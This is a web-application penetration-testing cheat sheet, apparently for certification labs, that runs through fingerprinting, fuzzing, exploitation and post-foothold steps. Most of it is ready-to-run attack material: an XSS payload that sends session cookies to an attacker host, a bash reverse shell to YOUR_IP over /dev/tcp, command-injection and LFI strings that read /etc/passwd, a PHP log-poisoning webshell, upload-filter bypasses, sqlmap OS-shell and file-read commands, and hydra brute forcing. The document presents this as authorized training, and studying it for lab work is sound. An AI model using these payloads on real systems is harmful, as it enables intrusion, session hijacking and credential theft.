# 02. Web Application Penetration Testing Methodology

> **Legal & NDA Compliance Notice:** This playbook contains strictly general offensive security methodologies, public tool syntax, and training references for authorized penetration testing and lab environments. No proprietary INE exam content, spoilers, or flags are included.

## Web Exploitation Workflow & Command Reference

**Core Assessment Philosophy:** Web applications often expose high-value footholds—hidden directories, administrative credentials, outdated CMS plugins, or internal service proxies. Always test every credential harvested from a web application or database across SSH, SMB, and WinRM (credential reuse).

---

### Phase 1 — First 5 Minutes on Any Web Port

```bash
whatweb http://$IP/                       # Web server, CMS, and framework fingerprinting
curl -I http://$IP/                       # Inspect response headers (Server / X-Powered-By)
curl -s http://$IP/robots.txt             # Check disallowed paths and hidden endpoints
curl -s http://$IP/sitemap.xml
curl -s http://$IP/.git/HEAD              # Check for exposed Git repositories
nmap -p 80 --script=http-enum,http-title,http-methods $IP
```

* **Manual Walkthrough:** Browse the entire application with Burp Suite proxying traffic. Submit every form and log all suspicious URL/body parameters (`?id=`, `?page=`, `?url=`, `?file=`, `?search=`).
* **Version Lookup:** Whenever a specific CMS or software version is identified, run `searchsploit` immediately.

---

### Phase 2 — Content, vHost & Parameter Fuzzing

```bash
# Directory and file discovery (use -fc 403 to filter noise when needed)
ffuf -u http://$IP/FUZZ -w /usr/share/wordlists/dirb/common.txt
ffuf -u http://$IP/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -fc 403
ffuf -u http://$IP/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.txt,.bak,.old,.zip,.sql
gobuster dir -u http://$IP/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,old
feroxbuster -u http://$IP/ -d 2 -x php,bak,old,txt

# Virtual host (vHost) discovery when domain responses differ from raw IP
ffuf -u http://$IP/ -H "Host: FUZZ.DOMAIN" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs SIZE

# Hidden GET parameter discovery
arjun -u http://$IP/page.php
ffuf -u "http://$IP/page.php?FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs SIZE
```

---

### Phase 3 — Vulnerability Testing & Exploitation

#### 1) Default Credentials & Login Brute Force
* Test common default pairs manually first: `admin:admin`, `admin:password`, `tomcat:s3cret`, `root:root`, `admin:admin123`.
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login.php:username=^USER^&password=^PASS^:Invalid" -V
```

#### 2) Cross-Site Scripting (XSS) -> Session Hijacking / RCE
* Probe every reflected input field and parameter:
```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
"><svg onload=alert(document.cookie)>
```
* **Stored XSS Cookie / Token Theft** (when an administrator views submitted logs/messages):
```html
<script>new Image().src="http://YOUR_IP:8000/x?c="+document.cookie</script>
```
```bash
nc -lvnp 8000        # Capture incoming session cookie or trigger second-stage JS payload
```
* **Chaining to RCE:** Authenticate as admin (or trigger CSRF via XSS) -> upload a malicious plugin/theme containing a PHP reverse shell (e.g., WonderCMS `CVE-2023-41425`).

#### 3) SQL Injection (SQLi)
* Quick manual probes: `'`, `"`, `' OR 1=1-- -`, boolean comparison (`1 AND 1=1` vs `1 AND 1=2`), and time-based blind (`' OR SLEEP(5)-- -`).
```bash
sqlmap -u "http://$IP/page.php?id=1" --batch
sqlmap -u "http://$IP/page.php?id=1" --batch --dbs
sqlmap -u "http://$IP/page.php?id=1" --batch -D DBNAME -T users --dump
sqlmap -u "http://$IP/page.php?id=1" --batch --os-shell
sqlmap -u "http://$IP/page.php?id=1" --batch --file-read=/etc/passwd
sqlmap -r request.txt -p username --batch --level=3 --risk=2
```
* **Manual UNION-Based Workflow:** `' ORDER BY 5-- -` -> `' UNION SELECT 1,2,3-- -` -> `' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -`
* **Primary Objective:** Dump the `users` table for admin login bypass or cross-service credential reuse.

#### 4) OS Command Injection
* Test any form interacting with system utilities (`ping`, `traceroute`, `nslookup`, report generators):
```bash
; id
| id
&& id
$(id)
`id`
127.0.0.1; cat /etc/passwd
; sleep 5                 # Time-based blind confirmation
```
* **Reverse Shell Payload** (URL-encode special characters in Burp if required):
```bash
; bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
```

#### 5) Local / Remote File Inclusion (LFI / RFI)
```text
?page=../../../../etc/passwd
?page=....//....//....//etc/passwd
?page=php://filter/convert.base64-encode/resource=index.php     # Read PHP source code
?page=http://YOUR_IP/shell.txt                                  # Remote File Inclusion
```
* **Log Poisoning -> RCE:** Inject `<?php system($_GET['c']); ?>` into the `User-Agent` header via `curl` or Burp Repeater, then include `/var/log/apache2/access.log&c=id`.

#### 6) File Upload Bypass
* **Alternative Extensions:** `shell.phtml`, `shell.php5`, `shell.PHP`, `shell.php.jpg`
* **MIME-Type Spoofing:** Intercept in Burp and change `Content-Type` to `image/jpeg` (prepend GIF89a magic bytes if needed).
* **Built-in Webshell:** `/usr/share/webshells/php/php-reverse-shell.php`
* **Locate Uploaded File:** Fuzz common upload directories (`/uploads`, `/images`, `/files`, `/media`).

#### 7) Server-Side Request Forgery (SSRF)
* Inspect any parameter accepting a URL or host (`?url=`, `?uri=`, `?dest=`, `?redirect=`, `?feed=`, `?host=`, `?path=`):
```text
http://127.0.0.1/
http://127.0.0.1:8080/
http://localhost:INTERNAL_PORT/
```
* **Core Strategy:** Pivot through SSRF to reach internal services bound exclusively to `127.0.0.1` or filtered ports, fingerprint the internal service version, and exploit known CVEs (e.g., `request-baskets` SSRF -> internal `Maltrail` RCE).

#### 8) Known CMS / Software Vulnerabilities
```bash
searchsploit PRODUCT VERSION
wpscan --url http://$IP/ --enumerate u,vp,vt
wpscan --url http://$IP/ -U users.txt -P /usr/share/wordlists/rockyou.txt
nikto -h http://$IP/
```

---

### Phase 4 — Post-Foothold Actions After Web Shell

```bash
# 1) Hunt for cleartext database & app credentials in web configs
cat /var/www/html/config.php ; cat /var/www/html/wp-config.php ; cat /var/www/html/.env
grep -ri "password" /var/www/html/ 2>/dev/null | head -20

# 2) Identify internal localhost services and forward them locally
ss -tlnp
ssh -L 8080:127.0.0.1:8080 user@$IP        # Browse http://localhost:8080 locally

# 3) Immediate privilege escalation triage
sudo -l
# Pager escape (e.g., sudo systemctl status service): type !/bin/bash inside less
find / -perm -4000 2>/dev/null             # Check SUID binaries on GTFOBins
```

---

### Quick Triage Matrix: Indicator -> Hypothesis -> Tool / Payload

| Observation | Suspected Vulnerability | Tool / Command |
| :--- | :--- | :--- |
| Numeric parameter (`?id=1`) | SQL Injection | `sqlmap -u "..." --batch` |
| Network diagnostic form (`ping`/`lookup`) | OS Command Injection | `; id` or `; sleep 5` |
| Parameter accepting URL/URI | SSRF | `http://127.0.0.1:PORT/` |
| File/template parameter (`?page=`, `?file=`) | LFI / RFI | `../../../../etc/passwd` or `php://filter` |
| File upload form | Upload Filter Bypass | `shell.phtml` + `Content-Type: image/jpeg` |
| Authentication portal | Default Creds / Brute Force | `hydra http-post-form` |
| Input reflected in DOM | XSS | `` `"><img src=x onerror=alert(1)>` `` |
| Identified CMS / software version | Known CVE | `searchsploit` |
| Blank page or high `403` responses | Hidden directories/files | `ffuf -fc 403` |
| Internal service on `127.0.0.1` post-shell | Local Port Forwarding | `ssh -L 8080:127.0.0.1:8080 user@$IP` |
| Database password hash | Offline Cracking | `hashcat -m 3200` (bcrypt) / `john` |

---

### Key Web Assessment Rules

* **Enumerate all discovered HTTP/HTTPS ports broadly** before going deep on a single port—often a secondary port hosts an easier entry point.
* **Never ignore `403` filtering (`ffuf -fc 403`)**—valuable subdirectories frequently sit behind restricted parent paths.
* **Enforce immediate credential reuse:** Test every discovered web password against SSH, SMB, WinRM, and other portals.
* **Time-box rabbit holes:** If an endpoint yields nothing after 20–30 minutes, pivot to another service or attack vector and revisit later.

---
*Compiled by Mostafa Essam Mostafa (eCPPT) — Authorized Educational & Lab Reference Only.*
